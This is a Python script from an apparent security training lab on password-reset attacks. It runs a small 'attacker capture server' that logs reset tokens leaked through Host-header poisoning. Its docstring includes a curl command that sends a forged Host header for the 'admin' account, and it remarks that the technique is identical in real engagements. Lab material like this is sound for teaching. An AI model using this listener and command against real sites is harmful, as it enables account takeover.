#!/usr/bin/env python3
"""
vuln-labs :: 01-auth :: 07-password-reset (medium/hard)

Tiny standalone "attacker capture server" — stands in for what you'd
normally run on your own real domain (or use Burp Collaborator / a
public webhook site for) to catch the leaked token when a poisoned
password-reset link is visited.

Usage:
    python3 capture-server.py [port]   # default port 9000

Then set the Host header on your /forgot-password request to point at
wherever this is reachable, e.g.:
    curl -X POST http://localhost:8602/forgot-password \
      -H "Host: localhost:9000" -d "username=admin"

In a real engagement this would be your own domain name, not localhost
— the technique is identical either way.
"""
import sys
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import urlparse, parse_qs

port = int(sys.argv[1]) if len(sys.argv) > 1 else 9000

class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        parsed = urlparse(self.path)
        params = parse_qs(parsed.query)
        token = params.get('token', ['<none found>'])[0]
        print(f"\n[CAPTURED] {self.client_address[0]} hit {self.path}")
        print(f"[CAPTURED] token = {token}\n")
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"(simulated phishing page - token captured server-side)")

    def log_message(self, format, *args):
        pass  # keep stdout clean, we print our own lines above

print(f"[capture-server] listening on 0.0.0.0:{port} — waiting for the poisoned link to be visited...")
HTTPServer(('0.0.0.0', port), Handler).serve_forever()
